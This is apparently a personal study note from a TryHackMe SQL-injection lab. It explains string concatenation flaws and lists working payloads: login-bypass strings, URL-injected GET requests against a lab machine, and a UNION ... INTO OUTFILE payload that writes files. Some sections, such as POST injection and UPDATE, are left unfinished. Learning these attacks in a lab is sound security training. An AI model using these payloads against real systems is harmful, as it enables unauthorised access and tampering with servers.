---
title: SQL Injection
tags:
  - Tools
  - Hack
  - Penetration Test
---

## SQL Injection

I learned some basic knowledge of SQL injection in [Try Hack me](https://tryhackme.com/room/sqlilab).

### Introduction

SQL injection is a technique through which attackers can execute their own malicious SQL statements generally referred to as a malicious payload. Through the malicious SQL statements, attackers can steal information from the victim’s database; even worse, they may be able to make changes to the database. Our employee management web application has SQL injection vulnerabilities, which mimic the mistakes frequently made by developers.

Applications will often need dynamic SQL queries to be able to display content based on different conditions set by the user. To allow for dynamic SQL queries, developers often concatenate user input directly into the SQL statement. Without checks on the received input, string concatenation becomes the most common mistake that leads to SQL injection vulnerability. Without input sanitization, the user can make the database interpret the user input as a SQL statement instead of as data. In other words, the attacker must have access to a parameter that they can control, which goes into the SQL statement. With control of a parameter, the attacker can inject a malicious query, which will be executed by the database. If the application does not sanitize the given input from the attacker-controlled parameter, the query will be vulnerable to SQL injection attack. 



### Simple SQL Injection Example

- ##### SQL Injection 1: Input Box Non-String

  When a user logs in, the application performs the following query:

  ```mysql
  SELECT uid, name, profileID, salary, passportNr, email, nickName, password FROM usertable WHERE profileID=10 AND password = 'ce5ca67...'
  ```

  When logging in, the user supplies input to the profileID parameter. For this challenge, **the parameter accepts an integer**, as can be seen here:

  ```mysql
  profileID=10
  ```

  Since there is no input sanitization, it is possible to bypass the login by using any True condition such as the one below as the **ProfileID**

  ```mysql
  1 or 1=1-- -
  ```

- ##### SQL Injection 2: Input Box String

  This challenge uses the same query as in the previous challenge. However, **the parameter expects a string instead of an integer**, as can be seen here:

  ```
  profileID='10'
  ```

  Since it expects a string, we need to modify our payload to bypass the login slightly. The following line will let us in:

  ```
  1' or '1'='1'-- -
  ```

  Bypass the login and retrieve the flag.

- ##### SQL Injection 3 and 4: URL and POST Injection

  Here, the SQL query is the same as the previous one:

  ```mysql
  SELECT uid, name, profileID, salary, passportNr, email, nickName, password FROM usertable WHERE profileID='10' AND password='ce5ca67...'
  ```

  But in this case, the malicious user input cannot be injected directly into the application via the login form because some client-side controls have been implemented:

  ```javascript
  function validateform() {
      var profileID = document.inputForm.profileID.value;
      var password = document.inputForm.password.value;
  
      if (/^[a-zA-Z0-9]*$/.test(profileID) == false || /^[a-zA-Z0-9]*$/.test(password) == false) {
          alert("The input fields cannot contain special characters");
          return false;
      }
      if (profileID == null || password == null) {
          alert("The input fields cannot be empty.");
          return false;
      }
  }
  ```

  The JavaScript code above requires that both the profileID and the password only contains characters between a-z, A-Z, and 0-9. Client-side controls are only there to improve the user experience and is in no way a security feature as the user has full control over the client and the data it submits. For example, a proxy tool such as Burp Suite can be used to bypass the client side JavaScript validation. 

  - **SQL Injection 3: URL Injection**

    - This challenge uses a GET request when submitting the login form, as ```http://MACHINE_IP:5000/sesqli3/login?profileID=a&password=a```

    - The login and the client-side validation can then easily be bypassed by going directly to this URL: ```http://MACHINE_IP:5000/sesqli3/login?profileID=-1' or 1=1-- -&password=a```

    - The browser will automatically urlencode this for us. Urlencoding is needed since the HTTP protocol does not support all characters in the request. When urlencoded, the URL looks as follows:```http://MACHINE_IP:5000/sesqli3/login?profileID=-1%27%20or%201=1--%20-&password=a```

      The %27 becomes the single quote (') character and %20 becomes a blank space

  - ##### **SQL Injection 4: POST Injection**

    - When submitting the login form for this challenge, it uses the HTTP POST method. It is possible to either remove/disable the JavaScript validating the login form or submit a valid request and intercept it with a proxy tool such as Burp Suite and modify it.

      ``````Raw
      
      ``````

      

    - Change the last line command:

- ##### SQL Injection Attack on an UPDATE Statement

## SQL injection to Create Malicious Files

The important is this command:

```sql
select "abc" INTO OUTFILE "xxxfile"
```

This can write the content to the file you want.



To test a web database whether exist a vulnerability.

```
***' or 1=1 -- +
```



Besides, the ```UNION``` is also an important part which connects two different parts of SQL command. Usually, the former part of the SQL command is finished by the code manager.

```
***' or 1=1 UNION select "abc" INTO OUTFILE "xxxfile" -- +
```

This can write the "abc" to the file we want to create.